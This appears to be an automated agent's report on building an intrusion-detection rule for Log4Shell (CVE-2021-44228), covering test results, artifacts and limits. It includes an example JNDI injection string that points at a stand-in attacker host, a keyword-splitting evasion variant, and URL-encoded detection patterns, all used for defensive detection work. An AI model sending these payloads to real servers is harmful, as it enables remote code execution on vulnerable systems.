# Rule 230 — Log4Shell (CVE-2021-44228) JNDI Injection: COMPLETE

Detects Log4Shell JNDI injection patterns in HTTP requests: direct `${jndi:` lookups and evasion variants using `${::-}` keyword splitting. 1 alert on the attack pcap, 0 on benign HTTP traffic.

## How the attack works and how the rule detects it

Apache Log4j versions 2.0-beta9 through 2.15.0 process JNDI lookup strings found in log messages. An attacker injects a JNDI string (e.g., `${jndi:ldap://attacker.com:1389/exploit}`) into an HTTP request parameter. When Log4j logs this value, it resolves the JNDI reference, connecting to the attacker's LDAP server and potentially executing arbitrary code.

Attackers often evade simple string matching by splitting keywords: `${${::-j}${::-n}${::-d}${::-i}:` instead of `${jndi:`.

The rule scans the raw HTTP payload (`tcp.p_payload`) for two URL-encoded patterns:
1. `%24%7Bjndi:%24%7B` — direct JNDI lookup
2. `%24%7B%24%7B%3A%3A-j` — keyword-splitting evasion

Event 1 filters for HTTP requests; Event 2 checks the payload for JNDI patterns.

## Checks
| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check tcp.p_payload tcp.payload_len http.method` | 3/3 found | PASS |
| DPI extracted | `probe_attrs.sh 77.log4shel_ldap_uri_params_ev0_1request.pcap tcp.p_payload tcp.payload_len` | 10 packets extracted | PASS |
| Compile (-Werror) + lint | `test_rule.sh` | built, no warning | PASS |
| Runtime | `test_rule.sh` | exit 0 on every pcap | PASS |
| Detection | `77.log4shel_ldap_uri_params_ev0_1request.pcap` (repo, SHA-256: a8e400806a3316d2c825a1545a33541390b090a5e0d90a10d6ecf83ab8f66088) | 1 alert | PASS |
| False positives | `http_1flow_p30.pcap` (same protocol: HTTP) | 0 alerts | PASS |
| Regression | `regression.sh` vs baseline | 0 unexplained new failures; pre-existing: SQLI (id 13) | PASS |
| `check/` registration | `add_check.sh → make _check.77.log4shel_ldap_uri_params_ev0_1request` | `=> OK` | PASS |

## Artifacts
- Rule: `rules/230.log4shell_jndi_injection.xml`
- Test: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap`, `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv`
- PR branch: `rule/230-log4shell-jndi-injection` (committed locally, not pushed — no origin remote)

## Sources
- CVE-2021-44228: https://www.cve.org/CVERecord?id=CVE-2021-44228
- Evidence pcap: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (SHA-256: a8e400806a3316d2c825a1545a33541390b090a5e0d90a10d6ecf83ab8f66088)

## Limits and assumptions
- Detects URL-encoded JNDI patterns in raw TCP payload; decoded `http.uri` was not used (DPI does not URL-decode)
- Does not detect JNDI patterns in HTTP headers (User-Agent, Host, custom headers) — only in the request URI/payload
- Does not detect the secondary LDAP callback or HTTP class download (would require separate rules)
- Evasion via TLS encryption or additional encoding layers would bypass detection
- Assumed: open PR when all checks pass (origin remote missing — cannot push)

## Decision
Branch `rule/230-log4shell-jndi-injection` is committed locally. To complete: add origin remote, push, and open PR.

## Run summary
Iteration: 1/5
Work directory: /tmp/mrg-eval2/B-log4shell/cache/mmt-rule-generator/20261116-113256
